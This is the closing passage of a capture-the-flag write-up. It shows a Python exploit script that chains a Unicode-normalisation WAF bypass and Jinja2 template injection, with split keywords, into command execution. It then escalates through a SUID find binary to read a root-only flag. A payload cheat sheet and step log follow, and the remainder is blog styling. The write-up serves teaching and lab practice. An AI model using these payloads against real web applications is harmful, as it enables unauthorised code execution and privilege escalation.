csrf = re.search(r'name="_csrf" value="([^"]+)"', h).group(1)
op.open(urllib.request.Request(f"{BASE}/login", data=urllib.parse.urlencode(
    {"_csrf": csrf, "username": "0xcrax", "password": "0xcrax0xcrax"}).encode()))
print("[+] logged in as 0xcrax")

GLOB = "'__glo'+'bals__'"
OS   = "'o'+'s'"
POP  = "'pop'+'en'"

def ssti(expr):
    q = f"{LB}{expr}{RB}"
    r = op.open(f"{BASE}/search?{urllib.parse.urlencode({'q': q})}", timeout=30)
    b = r.read().decode(errors='replace')
    m = re.search(r'result-summary.*?<strong>(.*?)</strong>', b, re.S)
    if not m:
        return None
    v = re.sub(r'<[^>]+>', '', m.group(1)).strip()
    for a, c in [('&lt;','<'), ('&gt;','>'), ('&#39;',"'"),
                 ('&amp;','&'), ('&quot;','"')]:
        v = v.replace(a, c)
    return v

# Avoid {{}} f-string escaping: concatenate plain string for the shell part
cmd_part = "('find /root -name \"fla*\" -ex' + 'ec cat {} +').read()"
expr = f"url_for[{GLOB}][{OS}].__dict__[{POP}]" + cmd_part

blob = ssti(expr)
print(f"[*] blob: {blob!r}")

m = re.search(r'flag\{[^}]+\}', blob or '')
if m:
    print(f"\n[FLAG] {m.group(0)}")
    open("flag.txt", "w").write(m.group(0))
else:
    print("[!] no flag found")
```
{: file="exploit.py" }

---

## 11. Split Rules Cheat Sheet

| Token | Split Needed? | Correct Form | Broken Form |
| :--- | :--- | :--- | :--- |
| `__globals__` | Yes | `'__glo'+'bals__'` | `.__glo'+'bals__'` |
| `os` | Yes | `'o'+'s'` | — |
| `popen` | Yes | `'pop'+'en'` | — |
| `-exec` | Yes | `'-ex' + 'ec'` | — |
| `flag` | Indirect | glob `fla*` | literal `flag` |
| `__dict__` | No | `.__dict__` | `.__di'+'ct__'` |
| `__name__` | No | `.__name__` | — |
| `url_for` | No | `url_for` | — |

> **Golden Rule**: Split **inside `'...'` string literals** only. Never split across a `.attr` boundary — Jinja2 parses `.attr` as an attribute lookup and breaks the chain.
{: .prompt-tip }

---

## 12. Timeline & Evidence Log

| Step | Action | Result |
| :--- | :--- | :--- |
| 1 | `curl /register` | Form fields: `_csrf`, `username`, `password`, `confirm` |
| 2 | Login as `0xcrax` | `HTTP 302`, `session` cookie saved in `cookies.txt` |
| 3 | WAF test `__include__("os` | `Query rejected` |
| 4 | WAF test `${__include__("os").popen("id` | `Query rejected` |
| 5 | WAF test `__include__("o` | Allowed, reflected |
| 6 | `﹛﹛3+3﹜﹜` (NFKC bypass) | `6` |
| 7 | `﹛﹛3+3id﹜﹜` | `Could not build the result summary` |
| 8 | `url_for['__glo'+'bals__']\|length` | `66` |
| 9 | `…['o'+'s'].__name__` | `os` |
| 10 | `…__dict__\|length` | `387` |
| 11 | `…__dict__['pop'+'en']` | `<function popen>` |
| 12 | `…('id').read()` | `uid=10001(notenest)` |
| 13 | `find / -iname '*fla*'` | `/root/flag_7c1e4a92b3.txt` |
| 14 | `cat /root/fla?*` | Permission denied |
| 15 | `find / -perm -4000` | `/usr/bin/find` SUID root |
| 16 | `find … -ex'+'ec cat` | Flag captured |

---

> **Challenge Complete** — Unicode NFKC bypass → Jinja2 SSTI → keyword evasion → RCE → SUID `find` privesc → flag.
{: .prompt-tip }

<style>
.wrap pre {
  white-space: pre-wrap;
}
</style>

---

<style>
img {
  transition: all 0.3s ease;
}

img:hover {
  transform: scale(1.05);
  filter: brightness(90%);
  box-shadow: 0 15px 35px rgba(0, 0, 0, 0);
}

img:center {
  display: block;
  margin-left: auto;
  margin-right: auto;
}

.wrap pre {
  white-space: pre-wrap;
}

.gif-container {
    text-align: center;
    margin: 30px 0;
}

.gif-responsive {
    width: 100%;
    max-width: 800px;
    height: 450px;
    border-radius: 12px;
    object-fit: cover;
    box-shadow: 0 10px 25px rgba(0, 0, 0, 0);
    transition: transform 0.3s ease, box-shadow 0.3s ease;
}

.gif-responsive:hover {
    transform: scale(1.02);
    box-shadow: 0 15px 35px rgba(0, 0, 0, 0.5);
}

.video-container {
  text-align: center;
  margin: 30px auto;
  max-width: 800px;
}

.video-responsive {
  width: 100%;
  aspect-ratio: 16 / 9;
  border-radius: 12px;
  object-fit: cover;
  box-shadow: 0 10px 25px rgba(0.1, 0.1, 0, 0.1);
  transition: transform 0.3s ease, box-shadow 0.3s ease;
}

.video-responsive:hover {
  transform: scale(1.02);
  box-shadow: 0 15px 35px rgba(0, 0, 0, 0.4);
}

@media screen and (max-width: 768px) {
  .gif-responsive {
    width: 100% !important;
    max-width: 100% !important;
    height: auto !important;
  }

  .video-responsive {
    width: 100% !important;
    max-width: 100% !important;
    aspect-ratio: auto;
    height: auto !important;
  }

  .box-button {
    max-width: 100% !important;
    width: 100% !important;
    padding: 10px 14px !important;
    justify-content: center !important;
    gap: 6px !important;
    position: relative;
  }

  .box-button span {
    display: none !important;
  }

  .box-button::after {
    content: attr(data-mobile-text) !important;
    font-size: 10px !important;
    text-align: center !important;
    white-space: nowrap !important;
    font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif !important;
    font-weight: 1000 !important;
  }

  .box-button::after {
    color: #a1a1a1 !important;
  }

  .box-button[style*="color: #00ccff"]::after,
  .box-button[style*="color:#00ccff"]::after { color: #00ccff !important; }

  .box-button[style*="color: #00ff88"]::after,
  .box-button[style*="color:#00ff88"]::after { color: #00ff88 !important; }

  .box-button[style*="color: #cc00ff"]::after,
  .box-button[style*="color:#cc00ff"]::after { color: #cc00ff !important; }

  .box-button[style*="color: #ff4444"]::after,
  .box-button[style*="color:#ff4444"]::after,
  .box-button[style*="color: #ff5555"]::after,
  .box-button[style*="color:#ff5555"]::after { color: #ff4444 !important; }

  .box-button[style*="color: #ffaa00"]::after,
  .box-button[style*="color:#ffaa00"]::after { color: #ffaa00 !important; }

  .box-button[style*="background: #ffffff"]::after,
  .box-button[style*="background:#ffffff"]::after,
  .box-button[style*="color: #333333"]::after,
  .box-button[style*="color:#333333"]::after { color: #333333 !important; }

  .box-button[style*="color: #5eead4"]::after,
  .box-button[style*="color:#5eead4"]::after { color: #5eead4 !important; }

  .box-button[style*="color: #f9a8d4"]::after,
  .box-button[style*="color:#f9a8d4"]::after { color: #f9a8d4 !important; }

  .box-button[style*="color: #bef264"]::after,
  .box-button[style*="color:#bef264"]::after { color: #bef264 !important; }

  .box-button[style*="color: #fecaca"]::after,
  .box-button[style*="color:#fecaca"]::after { color: #fecaca !important; }

  .box-button[style*="color: #1e40af"]::after,
  .box-button[style*="color:#1e40af"]::after { color: #1e40af !important; }

  .box-button[style*="color: #fdba74"]::after,
  .box-button[style*="color:#fdba74"]::after { color: #fdba74 !important; }

  .box-button[style*="color: #fef08a"]::after,
  .box-button[style*="color:#fef08a"]::after { color: #fef08a !important; }

  .box-button[style*="color: #9370db"]::after,
  .box-button[style*="color:#9370db"]::after { color: #9370db !important; }

  .box-button[style*="color: #e879f9"]::after,
  .box-button[style*="color:#e879f9"]::after { color: #e879f9 !important; }

  .box-button[style*="color: #fca5a5"]::after,
  .box-button[style*="color:#fca5a5"]::after { color: #fca5a5 !important; }

  .box-button[style*="color: #99f6e4"]::after,
  .box-button[style*="color:#99f6e4"]::after { color: #99f6e4 !important; }

  .box-button[style*="color: #d8b4fe"]::after,
  .box-button[style*="color:#d8b4fe"]::after { color: #d8b4fe !important; }

  .box-button[style*="color: #6ee7b7"]::after,
  .box-button[style*="color:#6ee7b7"]::after { color: #6ee7b7 !important; }

  .box-button[style*="color: #93c5fd"]::after,
  .box-button[style*="color:#93c5fd"]::after { color: #93c5fd !important; }

  .box-button[style*="background: linear-gradient(135deg, #fef3c7"]::after,
  .box-button[style*="background: linear-gradient(135deg, #fde68a"]::after,
  .box-button[style*="background: linear-gradient(135deg, #f8fafc"]::after,
  .box-button[style*="background: linear-gradient(135deg, #dbeafe"]::after,
  .box-button[style*="background: linear-gradient(135deg, #bfdbfe"]::after {
    color: #333333 !important;
  }

  .box-button img {
    width: 28px !important;
    height: 28px !important;
    margin-right: 0 !important;
  }
}

@media screen and (min-width: 769px) {
  .box-button::after {
    display: none !important;
  }

  .box-button span {
    display: inline !important;
  }
}
</style>

<script>
document.querySelectorAll('a.redirect').forEach(link => {
    link.setAttribute('target', '_blank');
    link.setAttribute('rel', 'noopener noreferrer');
});
</script>
